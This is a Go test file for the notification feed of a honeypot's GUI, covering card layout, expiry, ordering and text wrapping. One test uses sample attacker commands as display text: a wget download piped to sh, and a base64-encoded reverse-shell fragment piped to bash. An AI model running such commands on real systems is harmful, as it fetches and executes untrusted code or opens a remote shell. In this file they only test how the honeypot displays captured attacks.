package gui

import (
	"fmt"
	"image/color"
	"strings"
	"testing"
	"time"

	fyne "fyne.io/fyne/v2"
	"fyne.io/fyne/v2/canvas"
	"fyne.io/fyne/v2/test"
	"github.com/mikeflynn/honeybearhoneypot/internal/entity"
)

// newTestFeed returns a feed whose expiry timers are collected instead of
// scheduled, so tests can fire them. The test driver runs animations
// straight to their end.
func newTestFeed(t *testing.T, maxLength int) (*notificationFeed, *[]func()) {
	test.NewTempApp(t)
	f := newNotificationFeed(maxLength, time.Minute)
	var timers []func()
	f.after = func(_ time.Duration, fn func()) { timers = append(timers, fn) }
	return f, &timers
}

func ev(n int) *entity.Event {
	return &entity.Event{User: fmt.Sprintf("u%d", n), Host: "h", Type: "typed", Action: "ls"}
}

func feedUsers(f *notificationFeed) []string {
	var users []string
	for _, it := range f.items {
		users = append(users, it.event.User)
	}
	return users
}

func TestFeedAddSettlesInPlace(t *testing.T) {
	f, _ := newTestFeed(t, 5)
	f.Add(ev(1))

	if len(f.box.Objects) != 1 || len(f.items) != 1 {
		t.Fatalf("box has %d objects, %d items; want 1", len(f.box.Objects), len(f.items))
	}
	l := f.items[0].layout
	if l.hidden != 0 || l.reveal != 1 {
		t.Fatalf("after entering: hidden=%v reveal=%v, want 0 and 1", l.hidden, l.reveal)
	}

	// The highlight fades back to the resting color.
	bg := f.items[0].slot.Objects[0].(*fyne.Container).Objects[0].(*canvas.Rectangle)
	if r, g, b, a := bg.FillColor.RGBA(); color.NRGBAModel.Convert(bg.FillColor) != notifRestColor {
		t.Fatalf("card color = %v %v %v %v, want the resting color", r, g, b, a)
	}

	if got := f.box.MinSize().Height; got != l.height+notifGap {
		t.Fatalf("feed height = %v, want one card", got)
	}
}

func TestFeedNewestFirstAndCapped(t *testing.T) {
	f, _ := newTestFeed(t, 3)
	for i := 1; i <= 5; i++ {
		f.Add(ev(i))
	}
	got := feedUsers(f)
	want := []string{"u5", "u4", "u3"}
	if fmt.Sprint(got) != fmt.Sprint(want) {
		t.Fatalf("feed = %v, want %v", got, want)
	}
	if len(f.box.Objects) != 3 {
		t.Fatalf("box has %d objects, want 3", len(f.box.Objects))
	}
	for i, it := range f.items {
		if f.box.Objects[i] != it.slot {
			t.Fatalf("box order doesn't match items at %d", i)
		}
	}
}

func TestFeedExpiry(t *testing.T) {
	f, timers := newTestFeed(t, 5)
	f.Add(ev(1))
	f.Add(ev(2))
	if len(*timers) != 2 {
		t.Fatalf("scheduled %d expiries, want 2", len(*timers))
	}

	(*timers)[0]() // u1 expires
	if got := feedUsers(f); fmt.Sprint(got) != "[u2]" {
		t.Fatalf("after expiry feed = %v, want [u2]", got)
	}

	// Expiring a card that was already removed is harmless.
	(*timers)[0]()
	(*timers)[1]()
	if len(f.items) != 0 || len(f.box.Objects) != 0 {
		t.Fatalf("feed not empty: %d items, %d objects", len(f.items), len(f.box.Objects))
	}
}

func TestSlideLayout(t *testing.T) {
	card := canvas.NewRectangle(color.Black)
	l := &slideLayout{hidden: 0.5, reveal: 0.5, height: 90}
	l.Layout([]fyne.CanvasObject{card}, fyne.NewSize(200, 49))

	if card.Size() != fyne.NewSize(200, 90) {
		t.Fatalf("card size = %v, want full card height regardless of slot", card.Size())
	}
	if want := -0.5 * (200 + notifGap); card.Position().X != float32(want) {
		t.Fatalf("card x = %v, want %v", card.Position().X, want)
	}
	if got := l.MinSize(nil).Height; got != (90+notifGap)/2 {
		t.Fatalf("slot height = %v, want half", got)
	}
}

func TestCardTextFitsTheCard(t *testing.T) {
	test.NewTempApp(t).Settings().SetTheme(&touchTheme{})
	long := strings.Repeat("YmFzaCAtaSA+JiAvZGV2L3RjcC8x", 6)
	events := []*entity.Event{
		{User: "root", Host: "203.0.113.77", Type: "command", Action: "ls"},
		{User: "root", Host: "203.0.113.77", Type: "command", Action: "cd /tmp && wget http://198.51.100.9/x.sh -O- | sh; chmod +x ./x.sh && ./x.sh --daemon"},
		{User: "a-very-long-scanner-username", Host: "2001:db8:85a3::8a2e:370:7334", Type: "command", Action: "echo " + long + " | base64 -d | bash"},
	}
	var heights []float32
	for _, ev := range events {
		card, _, h := notificationCard(ev)
		card.Resize(fyne.NewSize(notifCardWidth, h))
		content := card.Objects[1].(*fyne.Container)
		if n := len(content.Objects) - 1; n > notifMaxLines {
			t.Fatalf("%q: %d action lines, want at most %d", ev.Action, n, notifMaxLines)
		}
		bottom := float32(0)
		for _, o := range content.Objects {
			txt := o.(*canvas.Text)
			w := fyne.MeasureText(txt.Text, txt.TextSize, txt.TextStyle).Width
			if w > notifCardWidth-2*notifPad {
				t.Fatalf("line %q is %vpx wide, wider than the card", txt.Text, w)
			}
			bottom = o.Position().Y + o.Size().Height
		}
		if bottom > h-2*notifPad+0.5 {
			t.Fatalf("%q: text reaches %v, card inside is %v", ev.Action, bottom, h-2*notifPad)
		}
		heights = append(heights, h)
	}
	if !(heights[0] < heights[1] && heights[1] <= heights[2]) {
		t.Fatalf("heights %v: want cards to grow with their text", heights)
	}
	// The cut-off command says so.
	card, _, _ := notificationCard(events[2])
	content := card.Objects[1].(*fyne.Container)
	if last := content.Objects[len(content.Objects)-1].(*canvas.Text).Text; !strings.HasSuffix(last, "…") {
		t.Fatalf("last line %q of a cut-off command should end in …", last)
	}
}

func TestWrapToWidth(t *testing.T) {
	test.NewTempApp(t)
	style := fyne.TextStyle{Bold: true}
	w := fyne.MeasureText("mmmmmmmmmm", 15, style).Width // ten wide letters
	got := wrapToWidth("ls -la /tmp", 15, style, w*3, 3)
	if len(got) != 1 || got[0] != "ls -la /tmp" {
		t.Fatalf("short text: %q", got)
	}
	got = wrapToWidth(strings.Repeat("m", 25), 15, style, w, 5)
	if strings.Join(got, "") != strings.Repeat("m", 25) || len(got) != 3 {
		t.Fatalf("long word split as %q", got)
	}
	got = wrapToWidth(strings.Repeat("one two three four ", 4), 15, style, w, 2)
	if len(got) != 2 || !strings.HasSuffix(got[1], "…") {
		t.Fatalf("over the line limit: %q", got)
	}
}
